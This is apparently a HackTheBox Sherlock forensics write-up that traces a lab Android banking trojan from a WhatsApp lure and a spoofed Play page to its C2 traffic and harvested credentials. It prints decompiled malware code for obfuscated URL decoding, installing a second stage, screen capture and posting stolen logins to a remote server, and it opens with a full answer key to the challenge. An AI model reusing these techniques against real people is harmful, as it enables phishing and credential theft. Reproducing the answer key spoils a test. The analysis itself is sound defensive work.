---
title: "HackTheBox — PhantomBundle (Sherlock)"
machine: "PhantomBundle"
image: /machines/phantombundle.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Hard"
os: "Android"
date: "2026-12-21"
tags: ["sherlock", "dfir", "android", "malware-analysis", "phishing", "whatsapp", "chrome", "pcap", "aes-ctr", "accessibility-service", "credential-harvesting", "mitre-attack", "t1417-002"]
summary: "A Hard Android malware and forensics Sherlock: a WhatsApp lure from +201552869660 leads to a spoofed Google Play page, a GitHub-hosted downloader, and com.andorid.systemui — an accessibility-service trojan with AES-CTR C2 at 107.189.13.21:8080, a fake S1rBank notification and login flow, and harvested credentials."
---

## Overview

**PhantomBundle** is a Hard Android malware and digital-forensics Sherlock about a banking Trojan targeting **S1rBank** customers. The victim received a WhatsApp message advertising a free twelve-month "premium subscription bundle", followed a link to a spoofed Google Play page, and installed a downloader called **SubHub Pro**. The downloader fetched and launched a second-stage APK disguised as **com.andorid.systemui** (note the deliberate `andorid` typo). That second stage runs an accessibility service, beacons to a command-and-control server over HTTP with AES-CTR encrypted bodies, sends a fake S1rBank transaction notification, and presents a fake S1rBank login screen to harvest the victim's credentials.

The bundle has two evidence files:

- `android_triage.tar.gz` — 488 MiB extracted Android `/data` triage, including app APKs, WhatsApp databases, Chrome history/cache and system configuration.
- `capture.pcap` — 186,767-byte network capture taken after installation, containing the full cleartext envelope of the C2 protocol.

Everything below was recovered offline from the triage and PCAP. No malware was executed.

## Answers at a glance

| # | Task | Answer |
|---|---|---|
| 1 | What is the phone number that was used for phishing the victim? | `+201552869660` |
| 2 | When did the victim last visited the phishing site? | `2026-02-21 03:35:41` |
| 3 | What is the last line of the message content used to lure the victim into downloading the malicious application? | `Spots are extremely limited – act fast before they're gone! – act fast before they're` |
| 4 | The threat actor hosted the malicious application on a spoofed Google Play page. What is the account name of the last reviewer displayed on that page? | `Lara Croft` |
| 5 | What is the URL used by the downloader to download the second-stage malware? | `https://github.com/0xS1rx58/updater/releases/download/updater/icon.png` |
| 6 | What is the package name of the application executed by the downloader? | `com.andorid.systemui` |
| 7 | The malware uses a service to run in the background, silently collecting and exfiltrating data. What is the name of the class/service used to achieve this? | `C1AccessibilityService` |
| 8 | The second-stage malware runs a foreground service to maintain persistence. What is the title of the notification displayed by this service? | `System Update` |
| 9 | What is the full endpoint URL used by the second-stage malware for Command and Control (C&C) communication? | `http://107.189.13.21:8080/api` |
| 10 | What command in the second-stage malware is responsible for capturing a screenshot of the victim's device, and which component does it use to achieve this? | `71, ScreenshotCaptureActivity` |
| 11 | The second-stage malware generates a dynamic encryption key for C2 communication. Provide the encryption key. | `3BJCjd8ZFBCK/umyWUD9NuWOJE34Uq/p6Lb2kumv37k=` |
| 12 | The threat actor delivered a fake bank transaction notification to lure the victim into entering their credentials. What was the fake urgent notification that caused the victim to panic, leading to credential harvesting? | `Unauthorized transfer attempt: USD 2,000 from your account.` |
| 13 | Identify the credentials that the threat actor was able to harvest. | `Ali209714:Ali_3691Pass5` |
| 14 | What is the slogan text of the deceptive banking login portal presented to the user by the malware to steal credentials? | `NEXT GENERATION BANKING` |
| 15 | What is the MITRE ID of the subtechnique used to harvest credentials? | `T1417.002` |

## Artifact, integrity, and extraction

```text
PhantomBundle.zip                         270,243,349 bytes
  PhantomBundle/android_triage.tar.gz     271,670,788 bytes
  PhantomBundle/capture.pcap                  186,767 bytes
```

```bash
sha256sum PhantomBundle.zip
# 74116718bff784a72b8c91357f8f014d433078716be324b299ca63a14391b3ca

mkdir phantombundle && cd phantombundle
7z x -p'hacktheblue' ~/Downloads/PhantomBundle.zip
sha256sum PhantomBundle/android_triage.tar.gz PhantomBundle/capture.pcap
# baf15482dd745317b92b50f298108a117190cb7d24b08b369cb14d567fdbc895  android_triage.tar.gz
# 568fa7900469d50b09bfd0523f21193a66b5bf4cf0e07b667b9e22e149262f02  capture.pcap

mkdir triage && tar -xzf PhantomBundle/android_triage.tar.gz -C triage
```

The tar expands to an Android `/data` tree (488 MiB) whose timestamps put the victim activity on **21 February 2026**. The device timezone is `Africa/Cairo` (`persist.sys.timezone` in `data/property/persistent_properties`), UTC+2 on that date, while Chrome's history database and the PCAP timestamps are UTC.

Useful tooling for this investigation:

| Tool | Use |
|---|---|
| `apktool`, `jadx` | Decode both APKs to smali/Java sources |
| `sqlite3` | Query Chrome History, WhatsApp databases and system settings |
| `wa-crypt-tools` (`wadecrypt`) | Decrypt WhatsApp `crypt14` backups with the device key |
| `scapy` or Wireshark | Reassemble the C2 HTTP streams |
| `cryptography` | Reimplement the app's AES-CTR/NoPadding envelope |

## Timeline

| Time (UTC) | Event |
|---|---|
| 2026-02-21 03:10:09 | Lure message received in WhatsApp from `+201552869660` |
| 2026-02-21 03:12:00 | Lure message stored in WhatsApp database |
| 2026-02-21 03:32:31–03:35:41 | Victim visits `https://play-google.hrzn.run/`; four recorded visits, last at 03:35:41 |
| 2026-02-21 03:35:57 | Chrome downloads `SubHubPro.apk` from `https://play-google.hrzn.run/subhubpro.apk` |
| 2026-02-21 03:45:09 | `capture.pcap` begins (1,076 packets through 03:59:40) |
| 2026-02-21 03:46:39 | Second stage sends plaintext `init_key` to `107.189.13.21:8080/api` |
| 2026-02-21 03:46:41 | Controller queues command `42` (dump installed packages) |
| 2026-02-21 03:49:08 | Controller queues command `94` (read clipboard); device returns `1111` at 03:49:39 |
| 2026-02-21 03:53:32 | Controller queues command `73` (show notification) — delivered at 03:54:09 |
| 2026-02-21 03:55:03 | Controller queues command `74` (open fake login); delivered 03:55:39 |
| 2026-02-21 03:56:20 | Credentials `Ali209714` / `Ali_3691Pass5` exfiltrated in a type `174` message |
| 2026-02-21 03:59:40 | Capture ends while the every-30-second heartbeat continues |

## Tasks 1 and 3 — WhatsApp lure and sender phone number

The live WhatsApp databases under `data/data/com.whatsapp/databases/` only contained restored/system rows because the pre-install state had been reset. The real message was in the encrypted local backup:

```text
triage/data/media/0/WhatsApp/Databases/msgstore.db.crypt14   35,563 bytes
triage/data/media/0/WhatsApp/Backups/wa.db.crypt14           10,184 bytes
triage/data/data/com.whatsapp/files/key                         158 bytes (Java-serialized byte[])
```

`files/key` is the Android WhatsApp `crypt14` key file (a Java `byte[]` containing the key material). `wa-crypt-tools` decrypts both backups:

```bash
wadecrypt files/key msgstore.db.crypt14 msgstore_dec.db
wadecrypt files/key wa.db.crypt14 wa_dec.db
```

Querying `message` in `msgstore_dec.db` gives four rows; `_id = 4` is the incoming lure:

```sql
SELECT _id, chat_row_id, from_me, timestamp, received_timestamp, text_data
FROM message ORDER BY timestamp;
```

```text
_id=4  chat_row_id=2  from_me=0  timestamp=1771643409000  received_timestamp=1771643520231
```

Timestamp `1771643409000` = **2026-02-21 03:10:09 UTC** (`05:10:09` Cairo local). The full stored text is:

```text
🔐 Unlock 1 Full Year FREE – All Premium Subscriptions in One App

Netflix • Spotify • Disney+ • Hulu • Prime Video • Paramount+ • Apple TV+ • 60+ more

Get sponsored premium access for an entire year – 100% free!
Easily manage and track every subscription
Cancel anytime – zero risk, zero cost

To claim your 12-Month Free Bundle right now, install SubHub Pro and finish the 30-second setup here:

https://play-google.hrzn.run

Spots are extremely limited – act fast before they're gone! – act fast before they're
```

### Task 3 — last line

The final line as stored in the backup (it really does end at `they're`, with two en dashes `U+2013` and two ASCII apostrophes) is:

```text
Spots are extremely limited – act fast before they're gone! – act fast before they're
```

The task's masked flag confirms the word lengths and punctuation: `***** *** ********* ******* – *** **** ****** ****'** ****! – *** **** ****** ****'**`.

Answer: **`Spots are extremely limited – act fast before they're gone! – act fast before they're`**.

### Task 1 — sender phone number

Chat `_id = 2` uses `jid_row_id = 5` in `chat`. In `jid`, row 5 is the privacy LID `209011026690289@lid`. The `jid_map` table maps that LID to its phone-number JID:

```text
lid_row_id = 5  ->  jid_row_id = 6
jid row 6: user = 201552869660, server = s.whatsapp.net, raw_string = 201552869660@s.whatsapp.net
```

The device's own registration JID is a different number:

```text
triage/data/data/com.whatsapp/shared_prefs/com.whatsapp_preferences_light.xml
  <string name="self_lid">249430930387023@lid</string>
  <string name="registration_jid">201515464468</string>
  <string name="wamo_user_identifier">{"phone_number":"201515464468",...}</string>
triage/data/data/com.whatsapp/files/me -> 201515464468
```

So `+201515464468` is the victim and the phishing sender is **`+201552869660`**. The `wa.db` contact row for `201552869660@s.whatsapp.net` has `wa_name = 1983782364` and no saved display name.

Answer: **`+201552869660`**.

## Task 2 — last visit to the phishing site

Chrome's history is in `triage/data/data/com.android.chrome/app_chrome/Default/History`. The `urls` table contains only three sites:

| id | URL | Title | `last_visit_time` |
|---:|---|---|---|
| 1 | `https://www.instagram.com/` | Instagram | 13416101064685290 |
| 2 | `https://www.whatsapp.com/legal/terms-of-service?lg=en&lc=US` | Terms of Service | 13416108924015837 |
| 3 | `https://play-google.hrzn.run/` | SubHub Pro - Apps on Google Play | **13416118541174250** |

Chrome/WebKit timestamps are microseconds since 1601-01-01 UTC:

```python
from datetime import datetime, timedelta, timezone
datetime(1601, 1, 1, tzinfo=timezone.utc) + timedelta(microseconds=13416118541174250)
# 2026-02-21 03:35:41.174250+00:00
```

The `visits` table shows four visits to the spoofed Play page:

| Visit | UTC | Transition |
|---:|---|---|
| 6 | 2026-02-21 03:32:31 | LINK / typed |
| 7 | 2026-02-21 03:32:39 | RELOAD from visit 6 |
| 8 | 2026-02-21 03:35:36 | LINK / typed |
| 9 | **2026-02-21 03:35:41** | RELOAD from visit 8 |

The duplicate `last_visit_time` is the same final visit, `2026-02-21T03:35:41.174250Z`. The accepted answer uses UTC as stored by Chrome: **`2026-02-21 03:35:41`**.

Corroborating `downloads` rows show the victim downloading the APK seconds later:

```text
downloads.id = 1
target_path  = /storage/emulated/0/Download/SubHubPro.apk
start_time   = 13416118557510947  -> 2026-02-21 03:35:57 UTC
bytes        = 2448673 / 2448673
site_url     = https://play-google.hrzn.run/
referrer     = https://hrzn.run/
download URL = https://play-google.hrzn.run/subhubpro.apk
```

The downloaded file at `triage/data/media/0/Download/SubHubPro.apk` is 2,448,673 bytes, SHA-256 `90ec10d38f4a45a5a394fc6867b0e85f7a8d48fa8491fe873aeb3ba1b780332d`.

## Task 4 — last reviewer on the spoofed Google Play page

Chrome saved an offline snapshot of the phishing page at:

```text
triage/data/data/com.android.chrome/cache/Offline Pages/archives/98ad5742-5c40-404f-a42e-e63f5fecfcbf.mhtml
```

It is a 4.5 MB MHTML archive whose `Snapshot-Content-Location` is `https://play-google.hrzn.run/`. The HTML is a static imitation of a Google Play listing for **SubHub Pro** by **S1rSecure**, with fabricated stats (4.8 ★, 10.8K reviews, 700K+ downloads), screenshot images, and a `Ratings and reviews` section.

The three reviews appear in DOM order:

1. `Michael` — February 2026
2. `Elena Smith` — December 2025
3. `Lara Croft` — March 2025

The last reviewer displayed on the page is **`Lara Croft`**.

Answer: **`Lara Croft`**.

## Tasks 5 and 6 — SubHub Pro downloader and second-stage package

The installed downloader is `com.service.subhubpro` (`SubHub Pro`, version 1.0, minSdk 27, targetSdk 35). Its manifest requests `INTERNET` and `REQUEST_INSTALL_PACKAGES`, and declares a `<queries>` entry for `com.andorid.systemui`.

Decompiling `MainActivity.onCreate` with JADX reveals a two-step string decode:

```java
byte[] bArrDecode = Base64.decode(new StringBuilder(getString(R.string.lorem_ipsum)).reverse().toString(), 0);
byte[] bArr = new byte[bArrDecode.length];
for (int i = 0; i < bArrDecode.length; i++) {
    bArr[i] = (byte) (bArrDecode[i] ^ 126);
}
this.f2094y = new String(bArr);
```

The 96-character `lorem_ipsum` resource is Base64 text stored backwards; reversing it and XORing every decoded byte with `0x7E` gives:

```python
>>> enc = '==QGQ4AUQERHXEFDbowHa4wCRpxHRIBEJEhGR1wGN8xGSsBDRxwGK8hGOsQUGtkBM8ULG4UUTERHQxxCWowFZEVUE1gDKogF'
>>> bytes(b ^ 0x7e for b in base64.b64decode(enc[::-1])).decode()
'https://github.com/0xS1rx58/updater/releases/download/updater/icon.png'
```

On the button click, `MainActivity.x()` uses `DownloadManager.Request(Uri.parse(this.f2094y))` with title `"Download the plugin"` and saves the response as `icon.png` in the app's external Download directory. After download completes, it passes that file through a `FileProvider` content URI to the package installer (`application/vnd.android.package-archive`). Once `com.andorid.systemui` is installed, `MainActivity.w()` launches it with `getLaunchIntentForPackage("com.andorid.systemui")`, falling back to a launcher intent or application details screen.

So the downloader's URL is the GitHub release asset disguised as an icon:

```text
https://github.com/0xS1rx58/updater/releases/download/updater/icon.png
```

and the package it installs and executes is **`com.andorid.systemui`**.

The installed second-stage APK is at:

```text
triage/data/app/com.andorid.systemui-RSXPEFN4zkPOlAcSlbagmQ==/base.apk
size    1,768,160 bytes
sha256  ace742262d256671c7d21c0d2663badbac6c7dc27e3317b07f7d297bd1802868
```

## Tasks 7 and 8 — accessibility service and foreground notification

The second-stage package is `com.andorid.systemui` with label `System UI`, version 1.0. It requests a long list of dangerous permissions: `INTERNET`, `SEND_SMS`, `READ_SMS`, `READ_CONTACTS`, `WRITE_CONTACTS`, `READ_CALL_LOG`, `SYSTEM_ALERT_WINDOW`, `POST_NOTIFICATIONS`, `RECEIVE_BOOT_COMPLETED`, `READ_CLIPBOARD`, storage permissions and `BIND_ACCESSIBILITY_SERVICE`.

Its core component is the exported-by-binding accessibility service:

```xml
<service android:name="com.andorid.systemui.C1AccessibilityService"
         android:label="Update"
         android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
    <intent-filter>
        <action android:name="android.accessibilityservice.AccessibilityService"/>
    </intent-filter>
    <meta-data android:name="android.accessibilityservice" android:resource="@xml/b2"/>
</service>
```

### Task 7 — background collection service: `C1AccessibilityService`

`MainActivity.onCreate` schedules a runnable that starts `C1AccessibilityService` after 500 ms and finishes the activity. In `C1AccessibilityService.onServiceConnected()` the service:

- stores itself in static `f1731d` and reads `Settings.Secure.ANDROID_ID` into `f1733c`;
- creates notification channel `svc` / `Service` and calls `startForeground(1001, ...)`;
- calls `g.c(this)` to drive permission requests and accessibility setup;
- posts a runnable every 30,000 ms that starts a background thread performing the C2 heartbeat/command poll.

When `this.b` is enabled, `onAccessibilityEvent` watches `TYPE_VIEW_TEXT_CHANGED` (16) and `TYPE_VIEW_TEXT_SELECTION_CHANGED` (8192), and for any source node with text sends a `keylog_capture` event containing the text, package name, class name and timestamp. `p012i0.g` contains many other remote commands for SMS sending, contacts/call-log/SMS dumping, clipboard reading, notifications, the fake login screen and screen capture.

Answer: **`C1AccessibilityService`**.

### Task 8 — foreground notification title: `System Update`

`onServiceConnected` builds the foreground notification from string literals:

```java
((NotificationManager) getSystemService(NotificationManager.class))
    .createNotificationChannel(new NotificationChannel("svc", "Service", 2));
startForeground(1001, new Notification.Builder(this, "svc")
    .setContentTitle("System Update")
    .setContentText("Downloading...")
    .setSmallIcon(android.R.drawable.ic_dialog_info)
    .setPriority(-1)
    .build());
```

The title shown to the victim is **`System Update`** (with body text `Downloading...`), chosen to look like a normal system download.

Answer: **`System Update`**.

## Tasks 9 and 11 — C2 endpoint and dynamic AES key

The C2 URL is hidden in `p012i0.a` as a standard Base64 literal, used in the `Request.Builder.n(new String(Base64.decode(..., 0)))` call:

```text
aHR0cDovLzEwNy4xODkuMTMuMjE6ODA4MC9hcGk=
  -> http://107.189.13.21:8080/api
```

Every C2 request is `POST /api` with header `X-Device-ID: <android_id>` and User-Agent `okhttp/4.12.0`. The observed device ID in the PCAP is `c1282f3336d21ff5`, matching `Settings.Secure.ANDROID_ID`.

### Task 9 — full endpoint URL

Answer: **`http://107.189.13.21:8080/api`**.

### Task 11 — dynamic encryption key

On first run there is no `key` in `shared_prefs/secure_prefs.xml`. The service generates 32 random bytes (`new SecureRandom().nextBytes(bArr)`), Base64-encodes them, and sends an unencrypted `init_key` JSON request so the server learns the key:

```json
{
  "device_id": "c1282f3336d21ff5",
  "type": "init_key",
  "key": "3BJCjd8ZFBCK/umyWUD9NuWOJE34Uq/p6Lb2kumv37k\u003d\n"
}
```

The server replies `{"key_source":"new","status":"key_accepted"}`, and the key is saved in `triage/data/data/com.andorid.systemui/shared_prefs/secure_prefs.xml`:

```xml
<string name="key">3BJCjd8ZFBCK/umyWUD9NuWOJE34Uq/p6Lb2kumv37k=&#10;    </string>
```

The Base64 value (44 characters, 32 decoded bytes) is the answer:

```text
3BJCjd8ZFBCK/umyWUD9NuWOJE34Uq/p6Lb2kumv37k=
```

`p012i0.e.b(str, key)` generates a fresh 16-byte IV per request (`new SecureRandom().nextBytes(iv)`), encrypts the JSON plaintext with `AES/CTR/NoPadding`, and returns `Base64(iv || ciphertext)`. This value is sent as `Content-Type: text/plain; charset=utf-8`; responses are decrypted with the same key by `p012i0.e.a(str, key)`. The header `X-Device-ID` remains plaintext.

## Task 10 — screenshot command and component

Remote commands arrive in the decrypted response as a `commands_list` array; each item has a numeric `command` string and `params`. `p012i0.g.a` dispatches them through a Java `switch`:

| Command | Handler | Observed / effect |
|---:|---|---|
| `42` | `case 3` | Query installed packages, exfiltrate as type `131` |
| `94` | `case 11` | Read clipboard, exfiltrate as type `110` |
| `73` | `case 7` | `b()` shows a fake notification, acknowledges type `173` |
| `74` | `case 8` | Starts `LoginActivity`, reports type `174` |
| `71` | `case 6` | Starts `ScreenshotCaptureActivity` for screen capture |

For command **`71`**, `case 6` executes:

```java
Intent intent = new Intent(c1AccessibilityService, ScreenshotCaptureActivity.class);
intent.addFlags(268435456);
c1AccessibilityService.startActivity(intent);
e.d(c1AccessibilityService, "system", "140", B.g.j());
```

`com.andorid.systemui.ScreenshotCaptureActivity` obtains the `MediaProjectionManager` service, calls `createScreenCaptureIntent()` for result `1000`, then on approval creates a `VirtualDisplay` backed by an `ImageReader` at the screen's width, height and density. After a one-second delay, `E0.f` case 11 calls `acquireLatestImage()`, copies the pixel buffer into an `ARGB_8888` bitmap, compresses it to PNG, Base64-encodes it and sends `image_base64`, `width` and `height` as a type `140` exfiltration event.

The accepted format is command followed by the activity class: **`71, ScreenshotCaptureActivity`**.

## Tasks 12–15 — fake bank notification, credential theft, and MITRE mapping

### Decrypting the C2 PCAP

`capture.pcap` contains 1,076 packets from `192.168.2.12` between 2026-02-21 03:45:09 and 03:59:40 UTC. The command-and-control conversations are HTTP to `107.189.13.21:8080`; all payloads after `init_key` are Base64 text/plain envelopes encrypted with the key from Task 11. Reassembly with Scapy and the same AES-CTR routine makes every request and response readable:

```python
import base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

key = base64.b64decode("3BJCjd8ZFBCK/umyWUD9NuWOJE34Uq/p6Lb2kumv37k=")

def decrypt_c2(b64_text):
    raw = base64.b64decode(b64_text)
    iv, ct = raw[:16], raw[16:]
    dec = Cipher(algorithms.AES(key), modes.CTR(iv)).decryptor()
    return (dec.update(ct) + dec.finalize()).decode()
```

A heartbeat request decrypts to:

```json
{
  "device_id": "c1282f3336d21ff5",
  "type": "heartbeat",
  "battery": 68,
  "timestamp": 1771645598987
}
```

and a typical response is `{"status":"ok","commands_list":[],"server_time":...,"key_loaded_from":"file"}`. The controller's `server_time` is consistently ~18–20 seconds behind the Android device clock, so the device timestamps and PCAP arrival times are the more reliable timeline source.

Observed controller responses carrying commands:

```json
{"status":"ok","commands_list":[{"command":"42","params":{},"id":"cmd_1771645601_c1282f33"}], ...}
{"status":"ok","commands_list":[{"command":"94","params":{},"id":"cmd_1771645748_c1282f33"}], ...}
{"status":"ok","commands_list":[{"command":"73","params":{"title":"S1rBank Urgent Alert","m":"Unauthorized transfer attempt: USD 2,000 from your account.","priority":"high"},"id":"cmd_1771646012_c1282f33"}], ...}
{"status":"ok","commands_list":[{"command":"74","params":{},"id":"cmd_1771646103_c1282f33"}], ...}
```

Command `42` caused the victim device to POST a type `131` list of every installed package (including `com.andorid.systemui` and `com.service.subhubpro`). Command `94` caused a type `110` clipboard event whose text was `1111`.

### Task 12 — fake urgent notification

Command `73` passes `params.title`, `params.m` and `priority: "high"` to `p012i0.g.b()`. That method creates notification channel `push_channel` (`old`, importance 4), builds a notification with title from `title` and body from `message`/`m`, and sets defaults for a high-priority alert. The decrypted command parameters are:

```json
{
  "title": "S1rBank Urgent Alert",
  "m": "Unauthorized transfer attempt: USD 2,000 from your account.",
  "priority": "high"
}
```

The app acknowledged it with a type `173` event `{"s":"1"}` at 03:54:09 UTC. The fake urgent notification that made the victim panic was:

```text
Unauthorized transfer attempt: USD 2,000 from your account.
```

Answer: **`Unauthorized transfer attempt: USD 2,000 from your account.`**.

### Tasks 13–14 — fake S1rBank login and harvested credentials

Command `74` (`case 8` in `g.a`) launches `com.andorid.systemui.LoginActivity` with `FLAG_ACTIVITY_NEW_TASK` and `FLAG_ACTIVITY_CLEAR_TOP`, then reports type `174` with `msg: "login screen opened"`. The activity's layout is `res/layout/activity_login.xml`, styled as an S1rBank login:

- Heading: `S1rBank`
- Tagline under it (with `android:textAllCaps="true"`): `Next Generation Banking`
- `Welcome Back` / `Secure access to your digital vault`
- Fields: `Username / ID` (`@id/email_input`) and `Enter your password` (`@id/password_input`)
- Button: `Login`; footer: `S1rSecure`

### Task 14 — slogan

The layout source text is `Next Generation Banking`, rendered uppercase because `textAllCaps="true"`. HTB stores the accepted flag in its displayed uppercase form:

```text
NEXT GENERATION BANKING
```

Answer: **`NEXT GENERATION BANKING`**.

`LoginActivity.onCreate` attaches a click listener to `login_button`. When the victim submits, it reads both `EditText` values, gets the device `ANDROID_ID`, and calls:

```java
Map.Entry[] entryArr = {
    new AbstractMap.SimpleEntry("type", "Credentials"),
    new AbstractMap.SimpleEntry("Username", string),
    new AbstractMap.SimpleEntry("Password", string2)
};
e.d(loginActivity, string3, "174", Collections.unmodifiableMap(map));
```

`e.d` posts the map through the AES-CTR C2 channel as event type `174`. In the PCAP, at 03:56:20 UTC, the decrypted request is:

```json
{
  "device_id": "c1282f3336d21ff5",
  "data": {
    "type": "Credentials",
    "Username": "Ali209714",
    "Password": "Ali_3691Pass5"
  },
  "type": "174",
  "timestamp": 1771646180143
}
```

### Task 13 — harvested credentials

```text
Ali209714:Ali_3691Pass5
```

Answer: **`Ali209714:Ali_3691Pass5`**.

### Task 15 — MITRE ATT&CK subtechnique

The credential theft is performed by a native Android Activity that imitates the bank's login GUI and reads the entered username and password. In MITRE ATT&CK for Mobile this is **Input Capture: GUI Input Capture**, subtechnique ID **`T1417.002`** (its Enterprise ATT&CK counterpart is `T1056.002`). HTB accepted the Mobile ID `T1417.002`.

The accessibility service separately implements text-change collection (`keylog_capture`), which corresponds to Mobile `T1417.001` Keylogging, but the task's credential-harvesting question expects the fake login GUI subtechnique.

Answer: **`T1417.002`**.

## Indicators of compromise

| Type | Indicator |
|---|---|
| Phishing WhatsApp sender | `+201552869660` (`201552869660@s.whatsapp.net`, LID `209011026690289@lid`) |
| Spoofed Play Store | `https://play-google.hrzn.run/` |
| Downloader APK | `SubHubPro.apk` — SHA-256 `90ec10d38f4a45a5a394fc6867b0e85f7a8d48fa8491fe873aeb3ba1b780332d` |
| Second-stage URL | `https://github.com/0xS1rx58/updater/releases/download/updater/icon.png` |
| Second-stage APK | `com.andorid.systemui` — SHA-256 `ace742262d256671c7d21c0d2663badbac6c7dc27e3317b07f7d297bd1802868` |
| C2 endpoint | `http://107.189.13.21:8080/api` (HTTP `Server: Updater`, okhttp/4.12.0) |
| Device ID | `c1282f3336d21ff5` |
| C2 AES key | `3BJCjd8ZFBCK/umyWUD9NuWOJE34Uq/p6Lb2kumv37k=` |
| Fake notification | `S1rBank Urgent Alert` / `Unauthorized transfer attempt: USD 2,000 from your account.` |
| Fake banking GUI | `com.andorid.systemui.LoginActivity` — `S1rBank` / `NEXT GENERATION BANKING` |
| Harvested credentials | `Ali209714` / `Ali_3691Pass5` |
| Persistence | `C1AccessibilityService` foreground service, notification title `System Update`, BOOT_COMPLETED receiver `DownloadFiles` |

## Lessons learned

- **The lure lives in the encrypted WhatsApp backup, not the live SQLite file.** `msgstore.db.crypt14` plus the Java-serialized `files/key` decrypts with `wa-crypt-tools`; the `jid_map` table resolves the sender's privacy LID to `+201552869660`.
- **Chrome history timestamps are UTC WebKit microseconds.** The final visit to `play-google.hrzn.run` is at `2026-02-21 03:35:41` UTC, and Chrome's `downloads` table captures the APK URL and exact 2,448,673-byte download seconds later.
- **Strings and URLs are hidden with simple reversible transforms.** SubHub Pro reverses a Base64 string then XORs with `0x7E`; the result is a GitHub release URL masquerading as `icon.png`. The second stage stores its C2 URL as plain Base64.
- **C2 encryption is only as strong as its key exchange.** `init_key` declares the random 256-bit key in clear text. Once recovered from `secure_prefs.xml`, every `AES/CTR/NoPadding` body in the PCAP decrypts, exposing the commands and the stolen credentials.
- **The command dispatcher maps small integers to dangerous actions.** `71` launches screenshot capture via `ScreenshotCaptureActivity`, `73` sends the fake S1rBank notification, `74` launches the fake login activity, `42` dumps installed apps and `94` reads the clipboard.
- **Mobile ATT&CK uses different IDs from Enterprise.** Fake GUI login capture is `T1417.002` in Mobile ATT&CK, even though the same behavior maps to `T1056.002` in Enterprise ATT&CK.
